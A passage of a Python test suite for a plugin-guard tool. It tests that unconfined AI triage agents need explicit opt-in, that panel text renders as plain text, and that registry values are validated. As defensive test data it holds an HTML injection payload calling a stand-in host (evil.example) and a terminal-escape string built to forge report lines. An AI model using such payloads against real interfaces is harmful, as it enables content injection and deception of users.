    The fix is not a sandbox and not a blocklist. It is honesty about the
    guarantee: read_confined is False everywhere, so no agent is auto-selected
    and triage requires `--agent <name>` *and* `--allow-unsafe-agent` together.
    These tests hold that shut.
    """

    AGENTS = ("claude", "copilot")

    def setUp(self):
        super().setUp()
        self.tree = self.tmp / "tree"
        self.tree.mkdir()
        (self.tree / "f.txt").write_text("hi")

    def installed(self, *names):
        og.shutil.which = lambda b: ("/usr/bin/" + b) if b in names else None

    def audit(self, agent=None, allow=False):
        report, ok, _q, used = og.run_ai_audit(
            self.tree, "demo", SHA_B, None, None, agent=agent, allow_unsafe=allow)
        return ok, used, report

    def run_to_completion(self, agent, payload):
        """Let selection succeed and hand back a parseable report."""
        def fake_run(*args, **kwargs):
            return subprocess.CompletedProcess(
                args=args[0] if args else kwargs.get("args"),
                returncode=0, stdout=payload, stderr="")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))
        self.installed(agent)
        return og.run_ai_audit(self.tree, "demo", SHA_B, None, None,
                               agent=agent, allow_unsafe=True)

    # ---- the finding itself -------------------------------------------------

    def test_the_reported_agents_are_no_longer_auto_selected(self):
        """The exact reported condition: installed, nothing named, no override."""
        for agent in self.AGENTS:
            with self.subTest(agent=agent):
                self.installed(agent)
                ok, used, report = self.audit()
                self.assertFalse(ok, f"{agent} ran with no opt-in at all")
                self.assertIsNone(used, f"{agent} was selected for the user")
                self.assertIn("--agent", report, "the message must name --agent")
                self.assertIn("--allow-unsafe-agent", report)
                self.assertIn(f"`{agent}`", report,
                              "say which installed agent could be used")

    def test_both_reported_agents_are_gated_on_read_confinement_alone(self):
        for agent in self.AGENTS:
            with self.subTest(agent=agent):
                self.assertIn(agent, og.UNSAFE_AGENTS)
                self.assertEqual(og.missing_host_guarantees(agent), ["read_confined"],
                                 "these two are hardened on every other axis")

    def test_naming_the_agent_alone_is_still_refused(self):
        for agent in self.AGENTS:
            with self.subTest(agent=agent):
                self.installed(agent)
                ok, used, report = self.audit(agent=agent)
                self.assertFalse(ok)
                self.assertEqual(used, agent, "the refusal says what was refused")
                self.assertIn("read_confined", report)
                self.assertIn("--allow-unsafe-agent", report)

    def test_naming_the_agent_with_the_override_still_runs(self):
        """Failing closed is a gate, not a removal: the opt-in has to work."""
        for agent in self.AGENTS:
            with self.subTest(agent=agent):
                self.installed(agent)
                with self.assertRaises(SubprocessLaunched):
                    self.audit(agent=agent, allow=True)

    def test_the_profiles_record_why_confinement_is_unconfirmed(self):
        """The note is the evidence for the False; without it the flag is a
        bare assertion the next maintainer will be tempted to flip."""
        for agent in self.AGENTS:
            with self.subTest(agent=agent):
                notes = og.AGENT_PROFILES[agent]["notes"]
                self.assertIsNotNone(notes, f"{agent} must explain its gap")
                self.assertIn("widens", notes,
                              "--add-dir widens access rather than fencing it")
                self.assertIn("--allow-unsafe-agent", notes)

    def test_the_grant_flag_is_still_only_a_grant(self):
        """Guards the code the finding was about: --add-dir names the copy, and
        the read tools are handed over unprompted. Recorded here so that if the
        argv ever does gain a real confinement flag, this test fails and someone
        revisits read_confined instead of leaving it False forever."""
        sandbox = self.tmp / "sbx"
        sandbox.mkdir()
        copy = self.tmp / "candidate"
        copy.mkdir()
        argv = og._claude_argv("p", sandbox, copy, sandbox)
        self.assertIn("--add-dir", argv)
        self.assertIn(str(copy), argv)
        self.assertIn("Read", argv)
        self.assertEqual(argv[argv.index("--permission-mode") + 1], "dontAsk")

    # ---- what the human sees when triage does run ---------------------------

    def test_the_gap_label_exists_and_names_the_real_risk(self):
        label = og._HARDENING_GAP_LABELS["read_confined"]
        for claim in ("candidate copy", "absolute path"):
            self.assertIn(claim, label)

    def test_a_run_under_the_override_is_capped_with_the_read_gap(self):
        report, ok, _q, used = self.run_to_completion(
            "claude", json.dumps({"result": "FINDINGS: none"}))
        self.assertTrue(ok, "the opt-in path must still produce a review")
        self.assertEqual(used, "claude")
        self.assertIn(og._HARDENING_GAP_LABELS["read_confined"], report)
        self.assertIn("FINDINGS: none", report)

    def test_the_caveat_no_longer_measures_claude_against_itself(self):
        """claude is gated now, so "does not match the primary claude
        integration" would be a sentence about claude, comparing it to claude."""
        report, _ok, _q, _used = self.run_to_completion(
            "claude", json.dumps({"result": "ok"}))
        self.assertNotIn("primary `claude` integration", report)
        self.assertIn("does not confirm every hardening guarantee", report)

    # ---- message hygiene ----------------------------------------------------

    def test_no_message_prints_an_empty_list_or_parenthetical(self):
        """The eligible list is empty now. Every message that used to
        interpolate it has to have stopped."""
        cases = [
            (("claude",), None, False),
            (("claude", "copilot", "codex"), None, False),
            ((), None, False),
            (("claude",), "claude", False),
            (("codex",), "codex", False),
            (("opencode",), "opencode", False),
        ]
        for names, agent, allow in cases:
            with self.subTest(installed=names, agent=agent):
                self.installed(*names)
                _ok, _used, report = self.audit(agent=agent, allow=allow)
                self.assertNotIn("()", report, "empty parenthetical")
                self.assertNotIn(": .", report, "dangling list")
                self.assertNotIn(":._", report, "dangling list at end of message")
                self.assertNotIn("  ", report, "gap left by an empty interpolation")
                self.assertNotIn("confirmed: ", report,
                                 "the old 'choose a confirmed agent' offer is empty now")

    def test_help_text_prints_no_empty_list_or_parenthetical_either(self):
        """Sibling of the report-string check above, which covers only reports.

        --allow-unsafe-agent interpolates a derived set. Empty, it rendered
        "guarantees (); triage may then ..." — the same dangling parenthetical
        the refusal messages were reworked to avoid, in the one surface nothing
        was checking.
        """
        real = og.UNSAFE_AGENTS
        self.addCleanup(lambda: setattr(og, "UNSAFE_AGENTS", real))
        for gated in (real, frozenset(), frozenset({"crush"})):
            with self.subTest(gated=sorted(gated)):
                og.UNSAFE_AGENTS = gated
                for text in (og.agent_flag_help(), og.allow_unsafe_flag_help()):
                    self.assertNotIn("()", text, "empty parenthetical")
                    self.assertNotIn("( ", text)
                    self.assertNotIn("  ", text, "gap left by an empty interpolation")
                    self.assertNotIn(": .", text, "dangling list")

    def test_the_allow_unsafe_help_is_coherent_with_nothing_gated(self):
        """The branch that fires the day an agent earns every guarantee.

        It used to reuse the gated branch's trailing clause with only the leading
        semicolon sliced off, so the help said the flag "permits nothing" and
        then described what it permits — ungrammatical and self-contradictory, in
        the surface a user reads at exactly the moment it starts mattering.
        """
        real = og.UNSAFE_AGENTS
        self.addCleanup(lambda: setattr(og, "UNSAFE_AGENTS", real))
        og.UNSAFE_AGENTS = frozenset()
        text = og.allow_unsafe_flag_help()

        self.assertIn("no agent for this flag to permit", text)
        self.assertIn("passing it has no effect", text)
        # None of the gated branch's premises may leak in: with nothing gated the
        # flag unlocks no agent, is not required with --agent, and triage runs
        # without it. Each of these sentences would be false here.
        self.assertNotIn("triage may then let", text)
        self.assertNotIn("Required together with --agent", text)
        self.assertNotIn("no environment variable grants it", text)
        # Grammatical shape: one clause per sentence, no orphaned fragment left
        # by slicing a string built for the other branch.
        self.assertNotIn("permits nothing triage", text)
        self.assertNotIn(";", text, "a spliced-in clause from the gated branch")
        self.assertTrue(text[0].islower(), "argparse help starts lower-case")
        self.assertNotIn("  ", text)

    def test_the_agent_help_derives_its_claim_instead_of_asserting_it(self):
        """It said "no agent is chosen automatically" as static prose.

        That is a fact about the profiles, and every runtime message reads it
        from them. Hardcoded here, it would become a lie the day one agent earns
        the missing guarantee — in the surface a new user reads first.
        """
        self.assertIn("No agent is chosen automatically", og.agent_flag_help())
        self.assertIn("`read_confined`", og.agent_flag_help())

        real_profiles = dict(og.AGENT_PROFILES)
        real_unsafe = og.UNSAFE_AGENTS
        self.addCleanup(lambda: (setattr(og, "AGENT_PROFILES", real_profiles),
                                 setattr(og, "UNSAFE_AGENTS", real_unsafe)))
        confined = dict(real_profiles["claude"])
        confined["hardening"] = dict(confined["hardening"], read_confined=True)
        og.AGENT_PROFILES = dict(real_profiles, claude=confined)
        og.UNSAFE_AGENTS = frozenset(
            n for n in og.AGENT_PROFILES if og.missing_host_guarantees(n))

        text = og.agent_flag_help()
        self.assertNotIn("No agent is chosen automatically", text,
                         "the claim must retract itself once it stops being true")
        self.assertIn("claude", text)
        self.assertIn("is chosen automatically", text)

    def test_the_all_guarantees_confirmed_branch_still_renders(self):
        """The "eligible but none installed" message is unreachable today.

        It is kept deliberately, for the day an agent confirms all five. Kept
        code nobody executes rots, and this is a message a human would read at
        exactly the wrong moment, so drive it: give claude read_confined, install
        nothing, and require the advice to be "install one of these" rather than
        today's "nothing is auto-selectable".
        """
        real_profiles = dict(og.AGENT_PROFILES)
        real_unsafe = og.UNSAFE_AGENTS
        self.addCleanup(lambda: (setattr(og, "AGENT_PROFILES", real_profiles),
                                 setattr(og, "UNSAFE_AGENTS", real_unsafe)))
        confined = dict(real_profiles["claude"])
        confined["hardening"] = dict(confined["hardening"], read_confined=True)
        og.AGENT_PROFILES = dict(real_profiles, claude=confined)
        og.UNSAFE_AGENTS = frozenset(
            n for n in og.AGENT_PROFILES if og.missing_host_guarantees(n))
        self.assertNotIn("claude", og.UNSAFE_AGENTS, "claude is eligible in this world")

        self.installed()          # eligible, but nothing on disk
        _ok, used, report = self.audit()
        self.assertIsNone(used)
        self.assertIn("none of the AI CLIs with confirmed host-safety guarantees",
                      report)
        self.assertIn("claude", report)
        self.assertNotIn("()", report, "empty parenthetical")
        self.assertNotIn("  ", report)

        # And with a gated agent installed, that gets the footnote rather than
        # being silently ignored.
        self.installed("crush")
        _ok, _used, report = self.audit()
        self.assertIn("crush is installed but does not have confirmed "
                      "host-safety guarantees", report)

    def test_the_no_agent_message_explains_the_cause_not_a_missing_install(self):
        """With claude installed, "none are installed" would be simply false."""
        self.installed("claude")
        _ok, _used, report = self.audit()
        self.assertNotIn("are installed", report)
        self.assertIn("Installed here: `claude`", report)
        self.assertIn("no supported AI CLI confirms `read_confined`", report)

    def test_the_no_agent_message_says_the_rest_of_review_still_worked(self):
        """Triage is advisory; a reader must not read this as a failed review."""
        self.installed("claude")
        _ok, _used, report = self.audit()
        self.assertIn("The diff and the integrity checks above are unaffected",
                      report)

    def test_nothing_installed_says_so_without_blaming_the_opt_in(self):
        self.installed()
        _ok, used, report = self.audit()
        self.assertIsNone(used)
        self.assertIn("No supported agent is installed either", report)
        self.assertIn("Install", report)


class TestEveryDynamicTextSinkIsInert(GuardTestCase):
    """Qt's default `AutoText` sniffs a string and renders it as rich text.

    Almost everything this panel displays is attacker-influenced: plugin ids and
    refs come from a registry file the user can edit, unmanaged names are
    directory names anyone who can write the plugins folder chooses, the drift
    reason and last-check stamp are registry data, and the Omarchy version is
    another program's stdout. Any of them containing `<img src="http://…">`
    would make the panel issue a live fetch. Every Text element must pin
    PlainText, and that has to be checked element by element — a single
    occurrence somewhere in a repeater proves nothing about its siblings.
    """

    IMG = '<img src="http://evil.example/x.png" onerror="alert(1)">'

    def panel(self):
        return (REPO_ROOT / "widget" / "Panel.qml").read_text()

    # The dynamic sinks the panel has, keyed by a fragment of their text binding.
    # Each one has to be covered *in its own element*, so a new sink added
    # without a format ends up on this list rather than passing by proximity.
    DYNAMIC_SINKS = {
        "managed plugin id": "text: modelData.id",
        "state badge": "root.stateLabel(modelData.state)",
        "pinned commit, ref and candidate": '"pinned " + modelData.pinned',
        "enable command suggestion": '"omarchy plugin enable " + modelData.id',
        "review command suggestion": '"omarchy-guard review " + modelData.id',
        "drift reason and rollback command": "root.driftMessage(modelData)",
        "unmanaged directory name": '"• " + (modelData.id || modelData)',
        "omarchy version": '"Omarchy " + (root.omarchyVersion',
        "last check and timer state": '"Last check " + root.shortTime(root.lastCheck)',
        "load error": "if (root.loadError) return root.loadError",
        "check error": "text: root.checkError",
    }

    def test_every_text_element_pins_plaintext(self):
        missing = text_elements_missing_plaintext(self.panel())
        self.assertEqual(missing, [],
                         f"Text elements on Panel.qml lines {missing} do not pin "
                         "textFormat: Text.PlainText")

    def test_the_panel_has_the_text_elements_this_suite_thinks_it_does(self):
        """A parser that silently found nothing would make the check vacuous."""
        elements = qml_text_elements(self.panel())
        self.assertGreaterEqual(len(elements), 12, "the parser found almost nothing")
        # Exactly one format line per element: two would mean a stray line is
        # padding the count, none would mean a sink slipped through.
        bodies = "".join(body for _line, body in elements)
        self.assertEqual(bodies.count("textFormat: Text.PlainText"), len(elements),
                         "an element carries two format lines, or one carries none")

    def test_each_named_dynamic_sink_is_covered_in_its_own_element(self):
        elements = qml_text_elements(self.panel())
        for what, marker in self.DYNAMIC_SINKS.items():
            with self.subTest(sink=what):
                owning = [body for _line, body in elements if marker in body]
                self.assertEqual(len(owning), 1,
                                 f"expected exactly one Text element rendering {what}")
                self.assertIn("textFormat: Text.PlainText", owning[0],
                              f"the {what} sink does not pin PlainText")

    def test_no_element_selects_rich_or_styled_text(self):
        for line, body in qml_text_elements(self.panel()):
            for rich in ("Text.RichText", "Text.StyledText", "Text.AutoText"):
                with self.subTest(line=line, format=rich):
                    self.assertNotIn(rich, body)

    def test_a_single_stray_occurrence_cannot_cover_a_missing_one(self):
        """Mutation: drop each element's format line and the check must object.

        This is the assertion the previous version of the suite lacked. It
        searched a whole repeater block for the string, so one PlainText
        anywhere satisfied it while every sibling sink stayed on AutoText.
        """
        src = self.panel()
        elements = qml_text_elements(src)
        self.assertTrue(elements)
        for line, body in elements:
            with self.subTest(line=line):
                mutated = src.replace(body, body.replace(
                    "                textFormat: Text.PlainText\n", "", 1).replace(
                    "              textFormat: Text.PlainText\n", "", 1).replace(
                    "          textFormat: Text.PlainText\n", "", 1).replace(
                    "        textFormat: Text.PlainText\n", "", 1).replace(
                    "      textFormat: Text.PlainText\n", "", 1), 1)
                self.assertNotEqual(mutated, src, "the mutation did not apply")
                self.assertIn(line, text_elements_missing_plaintext(mutated),
                              "removing this element's format went unnoticed")

    def test_the_guard_does_not_mangle_a_hostile_name(self):
        """Inertness is the sink's job; the data must survive intact for review."""
        plugin_dir = og.PLUGINS_DIR / "demo"
        plugin_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: __import__("shutil").rmtree(plugin_dir, ignore_errors=True))
        cleaned = og.strip_control(self.IMG)
        self.assertEqual(cleaned, self.IMG, "no control chars to strip here")
        payload = json.loads(json.dumps({"unmanaged": [self.IMG]}))
        self.assertEqual(payload["unmanaged"][0], self.IMG)

    def test_control_characters_in_a_name_are_still_stripped(self):
        nasty = f"plug{ESC}[2Jin"
        self.assertNotIn(ESC, og.strip_control(nasty))

    def test_summary_sanitizes_an_unmanaged_directory_name(self):
        """Defence in depth: the sink pins PlainText, the source strips escapes."""
        nasty = f"evil{ESC}[2Jplugin"
        plugin_dir = og.PLUGINS_DIR / nasty
        plugin_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: __import__("shutil").rmtree(plugin_dir, ignore_errors=True))
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {}})
        data = json.loads(self.run_summary())
        names = [u["id"] for u in data["unmanaged"]]
        self.assertIn("evilplugin", names, data["unmanaged"])
        self.assertNotIn(nasty, names)
        self.assertNotIn(ESC, self.run_summary())


class TestCandidateStateIsExplicit(GuardTestCase):
    """A candidate is absent, malformed, or usable — never "close enough".

    `{"commit": <sha>, "reviewed": "false"}` used to display as reviewed and
    pass the adoption gate, because the gate asked `bool(...)` and `bool("false")`
    is True. A registry written by hand, by an older build, or by a JSON encoder
    that stringifies booleans would then walk an unreviewed upstream commit
    straight onto disk — through the one check the whole tool exists to enforce.
    Malformed values were also silently reported as "up to date", which hides a
    waiting update behind a typo.
    """

    SHA = SHA_B

    # (label, candidate value, expected state)
    ABSENT = [
        ("key missing", "__omit__"),
        ("explicit null", None),
    ]
    MALFORMED = [
        ("a list", []),
        ("a non-empty list", [{"commit": SHA_B}]),
        ("a string", "a string"),
        ("an integer", 7),
        ("no commit key", {"reviewed": True}),
        ("commit not a sha", {"commit": "not-a-sha"}),
        ("commit wrong type", {"commit": 5}),
        ("commit null", {"commit": None}),
        ('reviewed "false"', {"commit": SHA_B, "reviewed": "false"}),
        ('reviewed "true"', {"commit": SHA_B, "reviewed": "true"}),
        ("reviewed 0", {"commit": SHA_B, "reviewed": 0}),
        ("reviewed 1", {"commit": SHA_B, "reviewed": 1}),
        ("reviewed null", {"commit": SHA_B, "reviewed": None}),
        ("reviewed []", {"commit": SHA_B, "reviewed": []}),
        ("reviewed {}", {"commit": SHA_B, "reviewed": {}}),
    ]
    VALID_UNREVIEWED = [
        ("reviewed missing", {"commit": SHA_B}),
        ("reviewed False", {"commit": SHA_B, "reviewed": False}),
    ]
    VALID_REVIEWED = [
        ("reviewed True", {"commit": SHA_B, "reviewed": True}),
    ]

    def write(self, candidate):
        entry = {
            "remote": "https://github.com/x/demo", "ref": "refs/heads/main",
            "approved_commit": SHA_A, "approved_at": og.now_iso(),
            "approved_by": "test", "tree_digest": "v2:" + "0" * 64,
            "drift": False, "history": [],
        }
        if candidate != "__omit__":
            entry["candidate"] = candidate
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {"demo": entry}})

    def capture(self, fn, *args):
        out, err = io.StringIO(), io.StringIO()
        real_out, real_err = sys.stdout, sys.stderr
        sys.stdout, sys.stderr = out, err
        try:
            return fn(*args), out.getvalue(), err.getvalue()
        finally:
            sys.stdout, sys.stderr = real_out, real_err

    def list_output(self):
        _rc, out, _err = self.capture(og.cmd_list, types.SimpleNamespace(json=False))
        return out

    def summary_entry(self):
        return json.loads(self.run_summary())["managed"][0]

    def review(self):
        return self.capture(og.cmd_review, types.SimpleNamespace(
            id="demo", notify=False, agent=None, allow_unsafe_agent=False))

    def adopt(self, force=False):
        return self.capture(og.cmd_adopt, types.SimpleNamespace(
            id="demo", yes=True, force_unreviewed=force))

    def stub_install(self):
        """Let adopt past its gate without git, and record that it got there."""
        installed = []
        self._real_fetch, self._real_install = og.fetch_commit, og.install_pinned
        og.fetch_commit = lambda url, sha, dest: installed.append(sha)
        og.install_pinned = lambda pid, src: "v2:" + "1" * 64
        self.addCleanup(lambda: (setattr(og, "fetch_commit", self._real_fetch),
                                 setattr(og, "install_pinned", self._real_install)))
        return installed

    # ---- classification -----------------------------------------------------

    def test_absent_candidates_are_absent(self):
        for label, value in self.ABSENT:
            with self.subTest(case=label):
                self.write(value)
                state, cand, reason = og.candidate_state(self.entry())
                self.assertEqual(state, "absent")
                self.assertIsNone(cand)
                self.assertEqual(reason, "")

    def test_malformed_candidates_are_malformed(self):
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                state, cand, reason = og.candidate_state(self.entry())
                self.assertEqual(state, "malformed", f"{label} was not rejected")
                self.assertIsNone(cand)
                self.assertTrue(reason, "a malformed candidate needs a reason")
                self.assertNotIn(ESC, reason)

    def test_valid_candidates_are_usable(self):
        for label, value in self.VALID_UNREVIEWED + self.VALID_REVIEWED:
            with self.subTest(case=label):
                self.write(value)
                state, cand, reason = og.candidate_state(self.entry())
                self.assertEqual(state, "ok")
                self.assertEqual(cand["commit"], self.SHA)
                self.assertEqual(reason, "")

    def test_only_the_literal_true_reads_as_reviewed(self):
        """The gate itself: `is True`, not truthiness."""
        for label, value in self.VALID_REVIEWED:
            with self.subTest(case=label):
                self.write(value)
                _s, cand, _r = og.candidate_state(self.entry())
                self.assertIs(cand.get("reviewed"), True)
        for label, value in self.VALID_UNREVIEWED:
            with self.subTest(case=label):
                self.write(value)
                _s, cand, _r = og.candidate_state(self.entry())
                self.assertIsNot(cand.get("reviewed"), True)
        # Every other value never reaches the gate at all.
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                _s, cand, _r = og.candidate_state(self.entry())
                self.assertIsNone(cand, f"{label} reached the gate")

    # ---- cmd_list -----------------------------------------------------------

    def test_list_reports_a_malformed_candidate_visibly(self):
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                out = self.list_output()
                self.assertIn("MALFORMED CANDIDATE", out, label)
                self.assertNotIn("up to date", out)
                self.assertNotIn("(reviewed)", out)
                self.assertNotIn(ESC, out)

    def test_list_reports_absence_as_up_to_date(self):
        for label, value in self.ABSENT:
            with self.subTest(case=label):
                self.write(value)
                out = self.list_output()
                self.assertIn("up to date", out)
                self.assertNotIn("MALFORMED", out)

    def test_list_reports_valid_candidates_unchanged(self):
        self.write({"commit": self.SHA, "reviewed": True})
        self.assertIn(f"update {self.SHA[:12]} (reviewed)", self.list_output())
        for _label, value in self.VALID_UNREVIEWED:
            self.write(value)
            self.assertIn(f"update {self.SHA[:12]} (UNREVIEWED)", self.list_output())

    # ---- cmd_summary --------------------------------------------------------

    def test_summary_shows_a_malformed_candidate_as_a_problem(self):
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                entry = self.summary_entry()
                self.assertEqual(entry["state"], "drift", label)
                self.assertFalse(entry["reviewed"])
                self.assertIn("registry candidate state is malformed",
                              entry["drift_reason"])
                self.assertNotIn(ESC, json.dumps(entry))

    def test_summary_counts_a_malformed_candidate_as_a_problem(self):
        self.write({"commit": self.SHA, "reviewed": "false"})
        data = json.loads(self.run_summary())
        self.assertEqual(data["counts"]["drift"], 1)
        self.assertEqual(data["counts"]["updates"], 0,
                         "a candidate that cannot be read is not a pending update")

    def test_summary_reports_valid_candidates_unchanged(self):
        self.write({"commit": self.SHA, "reviewed": True})
        entry = self.summary_entry()
        self.assertEqual(entry["state"], "reviewed")
        self.assertTrue(entry["reviewed"])
        self.assertEqual(entry["candidate"], self.SHA[:12])
        self.assertEqual(entry["drift_reason"], "")
        for _label, value in self.VALID_UNREVIEWED:
            self.write(value)
            entry = self.summary_entry()
            self.assertEqual(entry["state"], "update")
            self.assertFalse(entry["reviewed"])

    def test_summary_reports_absence_as_ok(self):
        for label, value in self.ABSENT:
            with self.subTest(case=label):
                self.write(value)
                entry = self.summary_entry()
                self.assertEqual(entry["state"], "ok")
                self.assertEqual(entry["candidate"], "")
                self.assertFalse(entry["reviewed"])

    def test_a_real_drift_reason_survives_alongside_a_malformed_candidate(self):
        self.write({"commit": self.SHA, "reviewed": 1})
        reg = og.load_registry()
        reg["plugins"]["demo"]["drift"] = True
        reg["plugins"]["demo"]["drift_reason"] = "installed files differ"
        og.save_registry(reg)
        entry = self.summary_entry()
        self.assertEqual(entry["state"], "drift")
        self.assertIn("installed files differ", entry["drift_reason"])
        self.assertIn("malformed", entry["drift_reason"])

    # ---- cmd_review and cmd_adopt -------------------------------------------

    def installed(self, *names):
        """Which AI CLIs this test pretends to have. Default: none."""
        og.shutil.which = lambda b: ("/usr/bin/" + b) if b in names else None

    def stub_fetch_and_diff(self, diff_text="diff --git a/f b/f\n+one\n"):
        """Let cmd_review run end to end without git.

        fetch_commit must actually create the tree: find_symlinks walks it.
        """
        real_fetch, real_diff = og.fetch_commit, og.build_diff

        def fake_fetch(url, sha, dest):
            Path(dest).mkdir(parents=True, exist_ok=True)
            (Path(dest) / "f").write_text("one\n")

        og.fetch_commit = fake_fetch
        og.build_diff = lambda url, old, new, tmp: diff_text
        self.addCleanup(lambda: (setattr(og, "fetch_commit", real_fetch),
                                 setattr(og, "build_diff", real_diff)))

    def review_with(self, agent=None, allow=False):
        return self.capture(og.cmd_review, types.SimpleNamespace(
            id="demo", notify=False, agent=agent, allow_unsafe_agent=allow))

    def test_review_without_an_agent_marks_the_candidate_reviewed(self):
        """`reviewed` records what review did, not whether an AI happened to run.

        It was bool(ai_ok). Once triage became opt-in that was False on every
        default run, so `adopt` demanded --force-unreviewed on the ordinary
        path — making the escape hatch routine, which is the one thing it must
        never be.
        """
        self.write({"commit": self.SHA})
        self.stub_fetch_and_diff()
        self.installed()
        rc, out, _err = self.review_with()
        self.assertEqual(rc, 0)
        candidate = self.entry()["candidate"]
        self.assertIs(candidate["reviewed"], True)
        self.assertIs(candidate["ai_ok"], False, "no AI ran, and that is recorded")
        self.assertTrue(Path(candidate["report"]).is_file(), "the report was written")
        self.assertTrue(Path(candidate["diff"]).is_file(), "the full diff was written")
        self.assertIn("AI triage did not run", out)

    def test_adopt_after_a_no_agent_review_needs_no_force_flag(self):
        """The documented quickstart: plain `review`, then plain `adopt`."""
        self.write({"commit": self.SHA})
        self.stub_fetch_and_diff()
        self.installed()
        self.review_with()
        installed = self.stub_install()
        rc, out, _err = self.adopt()
        self.assertEqual(rc, 0)
        self.assertEqual(installed, [self.SHA], "adopt must reach the install step")
        self.assertNotIn("--force-unreviewed", out)

    def test_adopt_still_refuses_a_candidate_review_never_examined(self):
        """--force-unreviewed keeps its original, narrower meaning."""
        self.write({"commit": self.SHA})          # never reviewed
        installed = self.stub_install()
        with self.assertRaises(og.GuardError) as caught:
            self.adopt()
        self.assertIn("has not been reviewed", str(caught.exception))
        self.assertEqual(installed, [])
        rc, _out, _err = self.adopt(force=True)
        self.assertEqual(rc, 0)
        self.assertEqual(installed, [self.SHA])

    def test_adopt_states_plainly_that_no_ai_triage_ran(self):
        """The human decides with the facts in front of them, not in a report.

        `reviewed` is now silent about whether an AI ever looked at this, so
        adopt has to say so at the moment of the decision.
        """
        self.write({"commit": self.SHA})
        self.stub_fetch_and_diff()
        self.installed()
        self.review_with()
        self.stub_install()
        _rc, out, _err = self.adopt()
        self.assertIn("AI triage: DID NOT RUN", out)
        self.assertIn("no AI opinion on this candidate", out)

    def test_adopt_names_the_agent_and_its_gaps_when_triage_ran(self):
        """A clean report from a steerable agent is not evidence of cleanliness."""
        self.write({"commit": self.SHA, "reviewed": True, "ai_ok": True,
                    "ai_agent": "claude"})
        self.stub_install()
        _rc, out, _err = self.adopt()
        self.assertIn("ran via `claude`", out)
        self.assertIn("read_confined", out)
        for gap in og.missing_host_guarantees("claude"):
            self.assertIn(gap, out, f"{gap} must be disclosed before confirming")
        self.assertIn("never approval", out)

    def test_adopt_distrusts_an_agent_name_out_of_the_registry(self):
        """registry.json is hand-editable; an unknown name is not echoed as vouched."""
        self.write({"commit": self.SHA, "reviewed": True, "ai_ok": True,
                    "ai_agent": "totally-legit-auditor"})
        self.stub_install()
        _rc, out, _err = self.adopt()
        self.assertIn("no recognised agent", out)
        self.assertIn("read the diff yourself", out)

    def test_adopt_sanitizes_a_hostile_agent_name(self):
        """The name above is inert, so asserting on escapes there proves nothing.

        This is the untrusted-input half of the same mechanism: `ai_agent` is a
        string out of an editable file, printed at the moment a human is being
        asked to approve an install. Feed it what an attacker would actually
        write — terminal escapes to repaint or retitle the screen, and a newline
        to forge a line of Guard's own reporting under it.
        """
        hostile = (f"{ESC}[2J{ESC}]0;pwned\x07evil"
                   "\nAI triage: ran via `claude`. Advisory evidence, never approval."
                   "\n  It confirmed every host-safety guarantee.")
        self.write({"commit": self.SHA, "reviewed": True, "ai_ok": True,
                    "ai_agent": hostile})
        self.stub_install()
        _rc, out, _err = self.adopt()

        self.assertIn("no recognised agent", out)
        self.assertNotIn(ESC, out, "an escape sequence reached the terminal")
        self.assertNotIn("\x07", out, "a BEL reached the terminal")
        for ch in out:
            self.assertFalse(ch != "\n" and ch != "\t" and ord(ch) < 0x20,
                             f"control byte {ord(ch):#04x} survived")

        # The forged lines must not stand on their own. safe_text folds the
        # newlines to spaces, so the injected text stays inside the parenthetical
        # on the line that already says the agent is unrecognised.
        for line in out.splitlines():
            self.assertNotEqual(
                line.strip(),
                "AI triage: ran via `claude`. Advisory evidence, never approval.",
                "registry content forged a line of Guard's own reporting")
            self.assertNotEqual(line.strip(), "It confirmed every host-safety "
                                "guarantee.")
        self.assertNotIn("\nAI triage: ran via", out)

    def test_adopt_truncates_an_over_long_agent_name(self):
        """An unbounded name would push the warning it sits in off the screen."""
        self.write({"commit": self.SHA, "reviewed": True, "ai_ok": True,
                    "ai_agent": "A" * 5000})
        self.stub_install()
        _rc, out, _err = self.adopt()
        self.assertIn("no recognised agent", out)
        self.assertNotIn("A" * 100, out, "the name was not capped")
        self.assertIn("…", out, "truncation must be visible, not silent")
        self.assertIn("read the diff yourself", out,
                      "the advice must survive the long name")

    def test_review_announces_triage_only_when_it_will_run(self):
        """The line printed immediately before the refusal said the opposite."""
        self.write({"commit": self.SHA})
        self.stub_fetch_and_diff()
        self.installed()
        _rc, out, _err = self.review_with()
        self.assertNotIn("running AI triage", out)


    def test_review_refuses_a_malformed_candidate(self):
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                with self.assertRaises(og.GuardError) as caught:
                    self.review()
                message = str(caught.exception)
                self.assertIn("Refusing to review", message, label)
                self.assertNotIn(ESC, message)

    def test_adopt_refuses_a_malformed_candidate(self):
        for label, value in self.MALFORMED:
            with self.subTest(case=label):
                self.write(value)
                with self.assertRaises(og.GuardError) as caught:
                    self.adopt()
                message = str(caught.exception)
                self.assertIn("Refusing to adopt", message, label)
                self.assertNotIn(ESC, message)

    def test_adopt_refuses_a_malformed_candidate_even_with_force_unreviewed(self):
        """--force-unreviewed waives review, not readability."""
        self.write({"commit": self.SHA, "reviewed": "true"})
        with self.assertRaises(og.GuardError) as caught:
            self.adopt(force=True)
        self.assertIn("Refusing to adopt", str(caught.exception))

    def test_review_and_adopt_report_absence_without_raising(self):
        for label, value in self.ABSENT:
            with self.subTest(case=label):
                self.write(value)
                rc, out, _err = self.review()
                self.assertEqual(rc, 0)
                self.assertIn("no pending update", out)
                rc, out, _err = self.adopt()
                self.assertEqual(rc, 0)
                self.assertIn("nothing to adopt", out)

    def test_only_the_literal_true_passes_the_adoption_gate(self):
        """The whole point: every non-True value must be refused."""
        for label, value in self.MALFORMED + self.VALID_UNREVIEWED:
            with self.subTest(case=label):
                self.write(value)
                installed = self.stub_install()
                with self.assertRaises(og.GuardError):
                    self.adopt()
                self.assertEqual(installed, [], f"{label} was installed")

    def test_the_gate_is_load_bearing_on_its_own(self):
        """Defence in depth, proved rather than assumed.

